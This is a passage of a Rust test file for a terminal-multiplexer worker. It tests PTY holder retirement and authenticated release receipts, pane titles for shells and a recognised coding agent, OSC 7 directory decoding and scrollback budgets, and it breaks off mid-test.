#[path = "bounded_input_tests.rs"]
mod bounded_input_tests;

use bounded_input_tests::{
    finish_captured_input_worker, input_handoff_worker, observe_worker_marker,
};

fn isolated_input_case(name: &str) -> bool {
    bounded_input_tests::isolated_input_case_in("terminal::worker::tests", name)
}

use std::{
    collections::BTreeMap,
    ffi::OsStr,
    fs,
    os::unix::fs::{PermissionsExt, symlink},
    sync::atomic::{AtomicUsize, Ordering},
    time::{Duration, Instant},
};

use tempfile::tempdir;

use super::*;

pub(super) fn isolated_retirement_worker_case() -> bool {
    use std::os::unix::ffi::OsStringExt;
    const CHILD: &str = "CAGENTS_TERMINAL_RETIREMENT_TEST_CHILD";
    let name = thread::current().name().unwrap().to_owned();
    if std::env::var(CHILD).as_deref() == Ok(name.as_str()) {
        return false;
    }
    let private = tempfile::Builder::new().prefix("tr-").tempdir().unwrap();
    fs::set_permissions(private.path(), fs::Permissions::from_mode(0o700)).unwrap();
    let output = private.path().join("child.log");
    let log = File::create(&output).unwrap();
    // This exact child inherits HOME and opaque caller authority unchanged.
    let mut child = std::process::Command::new(std::env::current_exe().unwrap())
        .args(["--exact", &name, "--nocapture", "--test-threads=1"])
        .env(CHILD, &name)
        .env("TMPDIR", private.path())
        .env("XDG_RUNTIME_DIR", private.path())
        .stdout(log.try_clone().unwrap())
        .stderr(log)
        .spawn()
        .unwrap();
    let deadline = Instant::now() + Duration::from_secs(40);
    let status = loop {
        if let Some(status) = child.try_wait().unwrap() {
            break status;
        }
        if Instant::now() >= deadline {
            // Remove only the owned fault before failure-only child cleanup,
            // so a holder already processing ReleaseProved can still finish.
            if let Ok(bytes) = fs::read(private.path().join("release-obstruction")) {
                let fault = PathBuf::from(std::ffi::OsString::from_vec(bytes));
                if fault.starts_with(private.path()) {
                    let _ = fs::remove_file(fault.join("discovery-link"));
                    let _ = fs::remove_dir(fault);
                }
            }
            let _ = child.kill();
            let _ = child.wait();
            panic!(
                "retirement child timed out; evidence: {}",
                private.keep().display()
            );
        }
        thread::sleep(Duration::from_millis(5));
    };
    let log = fs::read_to_string(output).unwrap();
    print!("{log}");
    assert!(
        status.success(),
        "retirement child failed ({status}); evidence: {}",
        private.keep().display()
    );
    assert!(log.contains(&name) && log.contains("1 passed; 0 failed"));
    true
}

fn retirement_test_proof() -> crate::model::HostSessionProof {
    crate::model::HostSessionProof {
        host_session_id: crate::model::HostSessionId::new(uuid::Uuid::new_v4().to_string()),
        boot_id: crate::daemon::read_boot_id().unwrap(),
        host_incarnation: crate::model::HostIncarnation::new(uuid::Uuid::new_v4().to_string()),
    }
}

#[track_caller]
fn wait_for_retirement_fact(ready: impl FnMut() -> bool) {
    crate::test_timing::eventually("the original retirement fact", ready);
}

#[test]
fn completed_retirement_waits_for_actual_tls_join() {
    if isolated_retirement_worker_case() {
        return;
    }
    let (handle, release, entered) = TerminalHandle::spawn_with_blocked_tls_for_test();
    entered
        .recv_timeout(crate::test_timing::EVENTUALLY)
        .unwrap();
    assert!(handle.is_completed());
    assert!(!handle.worker_joined_for_test());
    let source = shell_session("exit 0");
    let proof = retirement_test_proof();
    // The TLS stays blocked until released below, so a request that
    // waited for it would not return, and one that waited for a bounded
    // shutdown would take its whole timeout.
    let started = Instant::now();
    let handle = crate::test_timing::returns("the retirement request", move || {
        handle.begin_completed_retirement().unwrap();
        handle
    });
    assert!(started.elapsed() < WORKER_JOIN_TIMEOUT);
    assert!(matches!(
        handle.completed_retirement(&source, &proof),
        TerminalRetirement::Pending
    ));
    assert!(
        !handle.worker_joined_for_test(),
        "completion publication is not OS join"
    );
    drop(release); // also releases the real destructor if an assertion unwinds
    wait_for_retirement_fact(|| handle.inner.worker.native_settled_for_test());
    assert!(handle.worker_joined_for_test());
    assert!(
        matches!(
            handle.completed_retirement(&source, &proof),
            TerminalRetirement::Retained(_)
        ),
        "holderless TLS fixture cannot manufacture native exit evidence"
    );
}

#[test]
fn late_completed_retirement_reuses_naturally_settled_original_worker() {
    if isolated_retirement_worker_case() {
        return;
    }
    let source = shell_session("printf 'natural-retirement-result'; exit 7");
    let handle = TerminalHandle::spawn(source.clone(), TerminalConfig::default(), |_| {}).unwrap();
    let worker = Arc::clone(&handle.inner.worker);
    wait_for_retirement_fact(|| handle.is_completed() && worker.native_settled_for_test());
    assert!(handle.worker_joined_for_test());
    assert_eq!(TerminalHandle::reserved_worker_joins_for_test(), 0);
    assert!(
        !handle
            .inner
            .published
            .shutdown_requested
            .load(Ordering::Acquire)
    );
    assert!(handle.snapshot().lines.iter().any(|row| {
        row.cells
            .iter()
            .map(|cell| cell.text.as_str())
            .collect::<String>()
            .contains("natural-retirement-result")
    }));
    let original = handle
        .inner
        .published
        .original_holder_process
        .get()
        .unwrap();
    // SAFETY: F_GETFD takes no pointer and reads a descriptor the pin owns.
    let flags = unsafe { libc::fcntl(original.exit_readiness().as_raw_fd(), libc::F_GETFD) };
    assert!(flags >= 0 && flags & libc::FD_CLOEXEC != 0);
    let proof = retirement_test_proof();
    assert!(
        matches!(
            handle.completed_retirement(&source, &proof),
            TerminalRetirement::Pending
        ),
        "natural join does not request release"
    );
    handle.begin_completed_retirement().unwrap();
    assert!(Arc::ptr_eq(&worker, &handle.inner.worker));
    assert_eq!(
        TerminalHandle::reserved_worker_joins_for_test(),
        0,
        "late request must not acquire a new cleanup ticket"
    );
    assert!(matches!(
        handle.completed_retirement(&source, &proof),
        TerminalRetirement::Released
    ));
    handle.begin_completed_retirement().unwrap();
    assert!(matches!(
        handle.completed_retirement(&source, &proof),
        TerminalRetirement::Released
    ));
    assert!(handle.worker_joined_for_test());
}

#[test]
fn checked_close_waits_for_an_adopted_reaped_roots_exact_release() {
    if isolated_retirement_worker_case() {
        return;
    }
    let proof = retirement_test_proof();
    let paths = crate::daemon::RuntimePaths::discover().unwrap();
    let _lease = crate::daemon::HostLease::acquire(&paths, &proof).unwrap();
    let mut source = shell_session("printf 'already-reaped-console'; exit 1");
    source.continuity = crate::model::TerminalContinuity::DetachedSameBoot {
        host_session_id: proof.host_session_id.clone(),
        boot_id: proof.boot_id.clone(),
        host_incarnation: proof.host_incarnation.clone(),
    };
    let config = TerminalConfig {
        holder_recovery: Some(crate::terminal::holder::Recovery {
            source: source.clone(),
            previous_sources: Vec::new(),
            relaunches: Vec::new(),
            options: super::super::TerminalSpawnOptions::default(),
            execution_environment: None,
            execution_recipe: None,
            archived_history: None,
            launched_ceiling: None,
        }),
        ..TerminalConfig::default()
    };
    let (commands, receiver) = command_channel(1);
    let (events, event_receiver) = crossbeam_channel::unbounded();
    let (frozen, archived) = crossbeam_channel::bounded(1);
    let (finish, teardown) = crossbeam_channel::bounded(1);
    let wake_state = Arc::new(OnceLock::<std::sync::Weak<PublishedState>>::new());
    let wake = wake_state.clone();
    let published = Arc::new(PublishedState::new(
        true,
        Arc::new(move |_| {
            if wake
                .get()
                .and_then(std::sync::Weak::upgrade)
                .is_some_and(|published| published.frozen())
                && frozen.try_send(()).is_ok()
            {
                let _ = teardown.recv();
            }
        }),
    ));
    assert!(wake_state.set(Arc::downgrade(&published)).is_ok());
    let owner = joins::JoinOwner::new(published.clone(), joins::reserve().unwrap());
    let handle = TerminalHandle {
        inner: Arc::new(HandleInner {
            commands,
            events: event_receiver,
            published: published.clone(),
            worker: owner.clone(),
        }),
    };
    let (ready, initialized) = crossbeam_channel::bounded(1);
    let (begin, admitted) = crossbeam_channel::bounded(1);
    let worker_owner = owner.clone();
    let worker_source = source.clone();
    let worker_published = published.clone();
    owner.install(thread::spawn(move || {
        let _body = joins::BodyCompletion(worker_owner);
        let (mut worker, _) = Worker::start(
            worker_source,
            config,
            None,
            receiver,
            events,
            worker_published,
        )
        .unwrap();
        assert!(worker.child.exited_within(Duration::from_secs(5)).unwrap());
        // Adoption after this actual exit cannot capture a live root.
        // Keep its real pending exit report and PTY output for the worker.
        worker.child_identity = None;
        ready.send(()).unwrap();
        admitted.recv().unwrap();
        worker.run();
    }));
    initialized
        .recv_timeout(crate::terminal::SPAWN_START_TIMEOUT + Duration::from_secs(5))
        .unwrap();
    let expected = handle.holder_identity().unwrap().clone();
    let closer = handle.clone();
    let close_source = source.clone();
    let close_proof = proof.clone();
    let (result, closed) = crossbeam_channel::bounded(1);
    let closer = thread::spawn(move || {
        let outcome = closer.close_with_receipt(&close_source, &close_proof);
        let _ = result.send(outcome);
    });
    let mut decision_deadline = None;
    wait_for_retirement_fact(|| {
        if let Some(Command::CloseChecked { deadline, .. }) =
            &*published.priority_close.lock().unwrap()
        {
            decision_deadline = Some(*deadline);
        }
        decision_deadline.is_some()
    });
    begin.send(()).unwrap();
    archived
        .recv_timeout(crate::test_timing::EVENTUALLY)
        .expect("the worker never published its final archive");
    // The settled screen can be read before the worker has published its
    // retained ownership or joined. Let the close decision budget expire
    // while that final teardown is still pending.
    let early = closed.recv_deadline(decision_deadline.unwrap() + Duration::from_secs(1));
    finish.send(()).unwrap();
    drop(finish);
    closer.join().unwrap();
    assert!(
        matches!(early, Err(crossbeam_channel::RecvTimeoutError::Timeout)),
        "close returned before teardown: {early:?}"
    );
    closed.recv().unwrap().unwrap();
    assert!(handle.is_completed());
    assert!(
        crate::terminal::holder::cleanup::confirmed_with_role(
            &source,
            &expected,
            &proof,
            published.original_holder_role.get(),
        )
        .unwrap()
    );
}

#[test]
fn completed_retirement_waits_for_exact_holder_exit_and_authenticated_receipt() {
    if isolated_retirement_worker_case() {
        return;
    }
    use std::os::unix::{ffi::OsStrExt, fs::OpenOptionsExt};
    let proof = retirement_test_proof();
    let paths = crate::daemon::RuntimePaths::discover().unwrap();
    let _lease = crate::daemon::HostLease::acquire(&paths, &proof).unwrap();
    let mut source = shell_session("printf 'registered-retirement-result'; exit 0");
    source.continuity = crate::model::TerminalContinuity::DetachedSameBoot {
        host_session_id: proof.host_session_id.clone(),
        boot_id: proof.boot_id.clone(),
        host_incarnation: proof.host_incarnation.clone(),
    };
    let recovery = crate::terminal::holder::Recovery {
        source: source.clone(),
        previous_sources: Vec::new(),
        relaunches: Vec::new(),
        options: crate::terminal::TerminalSpawnOptions::default(),
        execution_environment: None,
        execution_recipe: None,
        archived_history: None,
        launched_ceiling: None,
    };
    let handle = TerminalHandle::spawn(
        source.clone(),
        TerminalConfig {
            holder_recovery: Some(recovery),
            ..TerminalConfig::default()
        },
        |_| {},
    )
    .unwrap();
    wait_for_retirement_fact(|| handle.is_completed() && handle.worker_joined_for_test());
    let record = handle.holder_identity().unwrap().clone();
    assert!(record.holder.is_current());
    assert!(
        !record.root.is_current(),
        "actual original PTY root must already be reaped"
    );
    let original = Arc::clone(
        handle
            .inner
            .published
            .original_holder_process
            .get()
            .unwrap(),
    );
    // SAFETY: F_GETFD takes no pointer and reads a descriptor the pin owns.
    let flags = unsafe { libc::fcntl(original.exit_readiness().as_raw_fd(), libc::F_GETFD) };
    assert!(flags >= 0 && flags & libc::FD_CLOEXEC != 0);
    let receipt = paths.directory.join("holders").join(format!(
        "{}-{}-{}.closed",
        record.terminal, record.holder.pid, record.holder.start
    ));
    // Exercise the existing real holder's durable-receipt retry, not a fake
    // publication flag or a substitute JoinOwner. Its exclusive destination
    // is deliberately a directory until after the original release attempt.
    fs::create_dir(&receipt).unwrap();
    struct ReleaseObstruction(PathBuf);
    impl Drop for ReleaseObstruction {
        fn drop(&mut self) {
            let _ = fs::remove_file(self.0.join("discovery-link"));
            let _ = fs::remove_dir(&self.0);
        }
    }
    let obstruction = ReleaseObstruction(receipt.clone());
    let fault_marker = std::env::temp_dir().join("release-obstruction");
    fs::write(&fault_marker, receipt.as_os_str().as_bytes()).unwrap();
    handle.begin_completed_retirement().unwrap();
    wait_for_retirement_fact(|| handle.inner.worker.native_settled_for_test());
    assert!(handle.worker_joined_for_test());
    assert_eq!(TerminalHandle::reserved_worker_joins_for_test(), 0);
    assert!(
        record.holder.is_current(),
        "receipt fault must retain the same live holder"
    );
    assert!(
        crate::daemon::child_reaper::has_outstanding_ownership(),
        "original holder Child custody must survive transfer out of JoinOwner"
    );
    match handle.completed_retirement(&source, &proof) {
        TerminalRetirement::WaitingForHolder(waiting) => {
            assert!(
                Arc::ptr_eq(&waiting, &original),
                "wait must use the held original descriptor"
            );
            assert_eq!(
                waiting.exit_readiness().as_raw_fd(),
                original.exit_readiness().as_raw_fd()
            );
            let mut event = libc::pollfd {
                fd: waiting.exit_readiness().as_raw_fd(),
                events: libc::POLLIN,
                revents: 0,
            };
            assert_eq!(
                unsafe { libc::poll(&mut event, 1, 0) },
                0,
                "original holder must still be alive"
            );
        }
        _ => panic!("join/release transfer falsely certified original holder exit"),
    }
    let directory = receipt.parent().unwrap();
    let discovery_link = receipt.join("discovery-link");
    fs::hard_link(
        directory.join(format!("{}.json", record.terminal)),
        &discovery_link,
    )
    .unwrap();
    // A live holder cannot have proved release while publication is blocked.
    // Treating its in-flight discovery as the final proof gives a different
    // error before the exact pinned holder has finished.
    let pending_close = handle.close_with_receipt(&source, &proof);
    fs::remove_file(discovery_link).unwrap();
    assert_eq!(
        pending_close,
        Err("The original terminal holder has not exited after release".into()),
    );
    let (started, waiting) = crossbeam_channel::bounded(1);
    thread::scope(|scope| {
        let terminal = &handle;
        let source = &source;
        let proof = &proof;
        let retired = scope.spawn(move || {
            terminal.completed_retirement_observing(source, proof, |process| {
                assert!(std::ptr::eq(process, original.as_ref()));
                assert!(!process.exited().unwrap());
                started.send(()).unwrap();
                process.wait_for_exit_until(Instant::now() + crate::test_timing::EVENTUALLY)
            })
        });
        waiting
            .recv_timeout(crate::test_timing::EVENTUALLY)
            .unwrap();
        drop(obstruction);
        fs::remove_file(fault_marker).unwrap();
        assert!(matches!(
            retired.join().unwrap(),
            TerminalRetirement::Released
        ));
    });
    wait_for_retirement_fact(|| {
        !record.holder.is_current() && !crate::daemon::child_reaper::has_outstanding_ownership()
    });
    handle.close_with_receipt(&source, &proof).unwrap();
    let exact_bytes = fs::read(&receipt).unwrap();
    let saved = receipt.with_extension("closed.saved");
    fs::rename(&receipt, &saved).unwrap();
    // Once the exact pinned holder has exited, its discovery record is absent,
    // and no receipt exists on disk, the dead holder can never publish one, so
    // retirement settles instead of blocking shutdown/upgrade forever (#8135).
    assert!(
        matches!(
            handle.completed_retirement(&source, &proof),
            TerminalRetirement::Released
        ),
        "dead pinned holder with absent discovery and missing receipt must settle"
    );
    assert_eq!(
        handle.close_with_receipt(&source, &proof),
        Err("The exact terminal holder exited without a matching release receipt".into()),
    );
    let mut wrong: serde_json::Value = serde_json::from_slice(&exact_bytes).unwrap();
    wrong["sources"] = serde_json::json!([vec![0u8; 32]]);
    let mut bad_receipt = fs::OpenOptions::new()
        .write(true)
        .create_new(true)
        .mode(0o600)
        .open(&receipt)
        .unwrap();
    bad_receipt
        .write_all(&serde_json::to_vec(&wrong).unwrap())
        .unwrap();
    bad_receipt.sync_all().unwrap();
    drop(bad_receipt);
    assert!(
        matches!(
            handle.completed_retirement(&source, &proof),
            TerminalRetirement::Retained(_)
        ),
        "a different source digest cannot certify this registered owner"
    );
    fs::remove_file(&receipt).unwrap();
    fs::rename(saved, &receipt).unwrap(); // restore actual untouched holder-written inode
    assert_eq!(fs::read(&receipt).unwrap(), exact_bytes);
    assert!(matches!(
        handle.completed_retirement(&source, &proof),
        TerminalRetirement::Released
    ));
    let mut wrong_source = source.clone();
    wrong_source
        .launch
        .arguments
        .push("different-source".into());
    assert!(matches!(
        handle.completed_retirement(&wrong_source, &proof),
        TerminalRetirement::Retained(_)
    ));
    assert_eq!(handle.holder_identity(), Some(&record));
}

#[test]
fn fallback_process_title_uses_launch_when_foreground_is_unavailable() {
    let mut launch = LaunchRecipe::shell(PathBuf::from("/repo/alpha")).unwrap();
    launch.program = "/usr/bin/fish".into();
    assert_eq!(
        super::foreground_process_title(None, &launch),
        "fish · alpha"
    );
}

/// Shell titles that only say where the shell is, which its pane's
/// place already names, against titles that say more.
#[test]
fn location_titles_are_told_from_titles_that_say_more() {
    use std::path::Path;
    let home = Path::new("/home/marvin");
    let directory = Path::new("/home/marvin/.local/share/cagents/projects/acme/billing-service");
    let locates = |title: &str| super::title_locates_only(title, directory, Some(home));
    // fish's default fish_title: `prompt_pwd -d 1 -D 1`, after the running
    // command cut to 20 characters, and after an ssh host.
    assert!(locates("/h/m/.l/s/c/p/a/billing-service"));
    assert!(locates("~/.l/s/c/p/a/billing-service"));
    assert!(locates("cargo build --releas ~/.l/s/c/p/a/billing-service"));
    assert!(locates("[fw16] ~/.l/s/c/p/a/billing-service"));
    // bash's and zsh's usual `user@host: dir`, with or without the space.
    assert!(locates(
        "marvin@fw16: ~/.local/share/cagents/projects/acme/billing-service"
    ));
    assert!(locates(
        "marvin@fw16:~/.local/share/cagents/projects/acme/billing-service"
    ));
    // A full absolute path.
    assert!(locates(
        "/home/marvin/.local/share/cagents/projects/acme/billing-service"
    ));
    assert!(locates(
        "/home/marvin/.local/share/cagents/projects/acme/billing-service/"
    ));
    // A directory with a space in its name.
    let spaced = Path::new("/home/marvin/My Projects/billing service");
    assert!(super::title_locates_only(
        "marvin@fw16: ~/My Projects/billing service",
        spaced,
        Some(home)
    ));
    assert!(super::title_locates_only(
        "~/M/billing service",
        spaced,
        Some(home)
    ));
    // Home is written as `~`.
    assert!(super::title_locates_only("~", home, Some(home)));
    assert!(super::title_locates_only(
        "marvin@fw16: ~",
        home,
        Some(home)
    ));
    assert!(!locates("~"), "home is not where this shell is");

    // Real titles are kept.
    for title in [
        "main.rs - VIM",
        "htop",
        "billing-service",
        "vim src/billing-service",
        "less /etc/billing-service.conf",
        "/h/m/.l/s/c/p/a/other-service",
        // The same name elsewhere is a file or another directory.
        "vim ~/notes/billing-service",
        "less /tmp/billing-service",
        "cat /h/m/.l/s/c/p/x/billing-service",
        "billing-service-ish /billing-service",
        "Release review",
        "",
    ] {
        assert!(!locates(title), "{title:?}");
    }
}

/// A shell whose own title only says where it is shows the foreground
/// command and its directory instead; a title that says more shows as
/// it is.
#[test]
fn a_shell_location_title_gives_way_to_the_foreground_command() {
    let directory = tempfile::tempdir().unwrap();
    let working = directory
        .path()
        .canonicalize()
        .unwrap()
        .join("billing-service");
    std::fs::create_dir(&working).unwrap();
    // The foreground command must stay put while the titles are compared:
    // the launch holder execs it, and one that exits leaves only its name.
    // A builtin readiness message proves the shell holds the foreground,
    // and its builtin read keeps it there until the worker drops.
    let (mut worker, events) = capture_worker_for(LaunchRecipe {
        unset_environment: Default::default(),
        // A Mac's /bin/sh becomes bash, and is named so.
        program: "/bin/bash".into(),
        arguments: vec!["-c".into(), "printf ready; IFS= read -r release".into()],
        working_directory: working.clone(),
        environment: BTreeMap::new(),
    });
    let deadline = Instant::now() + Duration::from_secs(10);
    let mut received = Vec::new();
    while !received.ends_with(b"ready") {
        match worker
            .pty_rx
            .recv_deadline(deadline)
            .expect("the shell never reported readiness")
        {
            PtyMessage::Bytes(bytes) => received.extend(bytes),
            other => panic!("the shell ended before reporting readiness: {other:?}"),
        }
    }
    let titles = |events: &Receiver<TerminalEvent>| {
        events
            .try_iter()
            .filter_map(|event| match event {
                TerminalEvent::TitleChanged(title) => Some(title),
                _ => None,
            })
            .collect::<Vec<_>>()
    };
    let _ = titles(&events);
    // fish's `prompt_pwd` form of where the shell is: each parent cut to
    // its first character, or two for a hidden one.
    let canonical = std::fs::canonicalize(&working).unwrap();
    let abbreviated = canonical
        .parent()
        .unwrap()
        .components()
        .filter_map(|component| match component {
            std::path::Component::Normal(name) => name.to_str(),
            _ => None,
        })
        .map(|name| {
            let keep = if name.starts_with('.') { 2 } else { 1 };
            format!("/{}", name.chars().take(keep).collect::<String>())
        })
        .collect::<String>()
        + "/billing-service";
    worker.process_output(format!("\x1b]2;{abbreviated}\x07").into_bytes());
    let shown = titles(&events);
    assert!(
        shown
            .iter()
            .all(|title| title.ends_with(" · billing-service") && !title.contains('/')),
        "{shown:?}"
    );
    let fallback = worker.display_title.clone();
    assert_eq!(fallback, "bash · billing-service");
    worker.process_output(b"\x1b]2;main.rs - VIM\x07".to_vec());
    assert_eq!(titles(&events), vec!["main.rs - VIM".to_owned()]);
    worker.process_output(format!("\x1b]2;cargo build {}\x07", canonical.display()).into_bytes());
    assert_eq!(titles(&events), vec![fallback.clone()]);
    // The observation timer keeps the command title, rather than handing
    // the row back to the location.
    worker.publish_fallback_title();
    assert_eq!(worker.display_title, fallback);
}

/// An agent recognized after the shell titled the pane takes the pane's
/// title from then on: its own, without the glyph that animates its
/// activity, or, while it sets none worth reading, what its provider calls
/// its conversation, then its command. The shell's title from before it
/// started does not outlive it (#6770).
#[test]
fn a_recognized_agent_replaces_the_shells_title() {
    let directory = tempdir().unwrap();
    let working = directory.path().canonicalize().unwrap().join("casmi");
    std::fs::create_dir(&working).unwrap();
    let executable = directory.path().join("claude");
    agent_sleep_fixture(&executable);
    let (mut worker, events) = capture_worker_for(LaunchRecipe {
        unset_environment: Default::default(),
        program: "/bin/bash".into(),
        arguments: vec![
            "-c".into(),
            "printf ready; read line; exec \"$AGENT\" 10".into(),
        ],
        working_directory: working.clone(),
        environment: BTreeMap::from([("AGENT".into(), executable.to_str().unwrap().into())]),
    });
    let deadline = Instant::now() + Duration::from_secs(10);
    let mut received = Vec::new();
    while !received.ends_with(b"ready") {
        match worker
            .pty_rx
            .recv_deadline(deadline)
            .expect("the shell never reported readiness")
        {
            PtyMessage::Bytes(bytes) => received.extend(bytes),
            other => panic!("the shell ended before reporting readiness: {other:?}"),
        }
    }
    let titles = |events: &Receiver<TerminalEvent>| {
        events
            .try_iter()
            .filter_map(|event| match event {
                TerminalEvent::TitleChanged(title) => Some(title),
                _ => None,
            })
            .collect::<Vec<_>>()
    };
    // The shell's location title, which the agent never replaces.
    worker.process_output(format!("\x1b]2;{}\x07", working.display()).into_bytes());
    assert_eq!(worker.display_title, "bash · casmi");
    // As bash and zsh write it; `bash · casmi` still names the shell.
    let located = format!("\x1b]2;marvin@fw16: {}\x07", working.display());
    worker.process_output(located.clone().into_bytes());
    worker.write_pty(b"start\n", "fixture input");
    let deadline = Instant::now() + Duration::from_secs(3);
    while worker.agent_process.is_none() {
        worker.observe_foreground();
        assert!(
            Instant::now() < deadline,
            "the agent was never recognized; {}",
            foreground_evidence(&worker)
        );
        std::thread::sleep(Duration::from_millis(5));
    }
    assert_eq!(worker.display_title, "claude · casmi");
    worker.process_output(located.into_bytes());
    assert_eq!(worker.display_title, "claude · casmi");
    let _ = titles(&events);

    worker.process_output("\x1b]2;⠂ Offline-mode cleanup\x07".as_bytes().to_vec());
    assert_eq!(titles(&events), ["Offline-mode cleanup"]);
    // Its spinner's next frames rename nothing, whether Braille, as earlier
    // Claude Code drew them, or the circles Claude Code 2.1.325 alternates, nor
    // does its idle star.
    for frame in ["⠐", "◐", "◑", "✳"] {
        worker.process_output(format!("\x1b]2;{frame} Offline-mode cleanup\x07").into_bytes());
        assert_eq!(titles(&events), Vec::<String>::new(), "{frame}");
        assert_eq!(worker.reported_title, "Offline-mode cleanup");
        assert_eq!(worker.display_title, "Offline-mode cleanup");
    }
    // A placeholder of its own gives way to its provider's name for it,
    // until the provider reports a conversation with none, as after /clear.
    worker.process_output("\x1b]2;✳ Claude Code\x07".as_bytes().to_vec());
    assert_eq!(worker.display_title, "Claude Code");
    let process = worker.agent_process.clone().unwrap();
    let report = |worker: &mut Worker, title: Option<&str>| {
        let (reply, result) = crossbeam_channel::bounded(1);
        worker.handle_command(Command::ApplyAgentActivity {
            process: Box::new(process.clone()),
            activity: Some(crate::agent::Activity::new(
                crate::agent::Provider::Claude,
                crate::agent::ActivityState::Idle,
            )),
            title: title.map(str::to_owned),
            reply,
            deadline: Instant::now() + Duration::from_secs(3),
        });
        result.recv().unwrap()
    };
    assert!(report(&mut worker, Some("Renew staging TLS")).is_some());
    assert_eq!(worker.display_title, "Renew staging TLS");
    worker.observe_foreground();
    assert_eq!(worker.display_title, "Renew staging TLS");
    // The shell's location title again is not the agent's.
    worker.process_output(format!("\x1b]2;{}\x07", working.display()).into_bytes());
    assert_eq!(worker.display_title, "Renew staging TLS");
    report(&mut worker, None);
    assert_eq!(worker.display_title, "claude · casmi");
    report(&mut worker, None);
    report(&mut worker, Some("Renew staging TLS"));
    assert_eq!(
        events
            .try_iter()
            .filter_map(|event| match event {
                TerminalEvent::ConversationTitleChanged(title) => Some(title),
                _ => None,
            })
            .collect::<Vec<_>>(),
        ["Renew staging TLS", "", "Renew staging TLS"]
    );

    // An agent that exits under a shell that sets no title leaves its own
    // behind, which names the foreground command no longer.
    worker.process_output("\x1b]2;⠂ Offline-mode cleanup\x07".as_bytes().to_vec());
    assert_eq!(worker.display_title, "Offline-mode cleanup");
    worker.adopt_agent_process(None);
    worker.agent_provider = None;
    worker.publish_fallback_title();
    assert!(
        worker.display_title.ends_with(" · casmi"),
        "{}",
        worker.display_title
    );
    worker.run();
}

#[test]
fn fallback_process_title_tracks_foreground_process_directory() {
    use std::io::Read as _;
    use std::os::unix::process::CommandExt;
    let directory = tempfile::tempdir().unwrap();
    let foreground_directory = directory.path().join("alpha");
    std::fs::create_dir(&foreground_directory).unwrap();
    let mut launch = LaunchRecipe::shell(directory.path().to_owned()).unwrap();
    launch.program = "/bin/false".into();
    // A successful spawn can precede Linux publishing the new /proc comm.
    // A builtin readiness message proves the shell has reached userspace;
    // its builtin read keeps that same process alive until inspection ends.
    let mut child = std::process::Command::new("/bin/sh")
        .args(["-c", "printf ready; IFS= read -r release || :"])
        .current_dir(&foreground_directory)
        .process_group(0)
        .stdin(std::process::Stdio::piped())
        .stdout(std::process::Stdio::piped())
        .spawn()
        .unwrap();
    let mut ready = [0; 5];
    child
        .stdout
        .as_mut()
        .unwrap()
        .read_exact(&mut ready)
        .unwrap();
    assert_eq!(&ready, b"ready");
    let title = super::foreground_process_title(Some(child.id() as libc::pid_t), &launch);
    child.stdin.take().unwrap().write_all(b"release\n").unwrap();
    assert!(child.wait().unwrap().success());
    // macOS's /bin/sh is a stub that becomes another shell.
    if cfg!(target_os = "macos") {
        assert!(title.ends_with(" · alpha"), "{title}");
    } else {
        assert_eq!(title, "sh · alpha");
    }
}

#[test]
fn a_second_search_window_cannot_cancel_the_first_windows_query() {
    let published = PublishedState::new(true, Arc::new(|_| {}));
    let first = published.prepare_search(Some(1), 4);
    let other = published.prepare_search(Some(2), 7);
    assert_eq!(first.load(Ordering::Acquire), 4);
    let replacement = published.prepare_search(Some(1), 5);
    assert_eq!(first.load(Ordering::Acquire), 5);
    assert_eq!(other.load(Ordering::Acquire), 7);
    drop((first, other, replacement));
    let local = published.prepare_search(None, 1);
    assert_eq!(published.searches.lock().unwrap().len(), 1);
    assert_eq!(local.load(Ordering::Acquire), 1);
}

/// Filling a history is what these cost, so the default budget's history
/// serves both of its contracts: it holds over ten thousand rows, and a
/// smaller budget holds less than half as many.
#[test]
fn default_scrollback_byte_budget_retains_over_ten_thousand_rows_and_a_smaller_budget_fewer() {
    let config = TerminalConfig::default();
    let retained = |max_scrollback| {
        let mut terminal = Terminal::new(TerminalOptions {
            cols: config.columns,
            rows: config.rows,
            max_scrollback,
        })
        .unwrap();
        terminal.vt_write(&b"output\r\n".repeat(20_000));
        terminal.scrollbar().unwrap().total
    };
    let default = retained(config.max_scrollback_bytes);
    assert!(
        default > 10_000,
        "the default budget retained only {default} rows"
    );
    let low = retained(2 * 1024 * 1024);
    assert!(
        default > low * 2,
        "a smaller budget must retain less history: low={low}, default={default}"
    );
}

#[test]
fn osc7_working_directory_accepts_this_host_and_decodes_its_path() {
    let mut terminal = Terminal::new(TerminalOptions {
        cols: 80,
        rows: 24,
        max_scrollback: 0,
    })
    .unwrap();
    terminal.vt_write(b"\x1b]7;file://workstation/tmp/my%20project\x1b\\");
    assert_eq!(
        terminal.pwd().unwrap(),
        "file://workstation/tmp/my%20project"
    );
    assert_eq!(
        working_directory_path(terminal.pwd().unwrap(), || Some("WORKSTATION")),
        Some(PathBuf::from("/tmp/my project"))
    );
    assert_eq!(
        working_directory_path("file://remote/tmp/project", || Some("workstation")),
        None
    );
    // Only a directory named by host needs this machine's name.
    let unasked = || -> Option<&str> { panic!("no host to compare") };
    assert_eq!(
        working_directory_path("file://localhost/tmp/project", unasked),
        Some(PathBuf::from("/tmp/project"))
    );
    assert_eq!(
        working_directory_path("file:///tmp/project", unasked),
        Some(PathBuf::from("/tmp/project"))
    );
    assert_eq!(
        working_directory_path("/tmp/project", unasked),
        Some(PathBuf::from("/tmp/project"))
    );
}

#[test]
fn a_terminal_whose_root_exits_ends_its_output_without_an_error() {
    let mut command = CommandBuilder::new("/bin/sh");
    command.args(["-c", "echo finished"]);
    command.cwd("/");
    let (exits, exited) = crossbeam_channel::bounded(1);
    let held = holder::spawn(
        command,
        PtySize {
            rows: 24,
            cols: 80,
            pixel_width: 0,
            pixel_height: 0,
        },
        exits,
    )
    .unwrap();
    nonblocking_writer(&File::from(held.master.duplicate().unwrap())).unwrap();
    let reader = Reader::start(&held.master, 8, Vec::new(), None).unwrap();
    let deadline = Instant::now() + Duration::from_secs(5);
    let mut output = Vec::new();
    loop {
        match reader.output.recv_deadline(deadline).unwrap() {
            PtyMessage::Bytes(bytes) => {
                reader.task.consumed();
                output.extend(bytes);
            }
            PtyMessage::Eof => break,
            PtyMessage::Error(error) => panic!("terminal ended with a read error: {error}"),
        }
    }
    assert!(String::from_utf8_lossy(&output).contains("finished"));
    assert_eq!(
        reader.task.done.recv_deadline(deadline),
        Err(RecvTimeoutError::Disconnected)
    );
    let status = exited
        .recv_timeout(Duration::from_secs(5))
        .unwrap()
        .unwrap();
    assert!(status.unwrap().success());
}

#[test]
fn completion_event_certifies_ended_worker_without_polling() {
    let handle = TerminalHandle::spawn(
        shell_session("printf 'final output'; exit 7"),
        TerminalConfig::default(),
        |_| {},
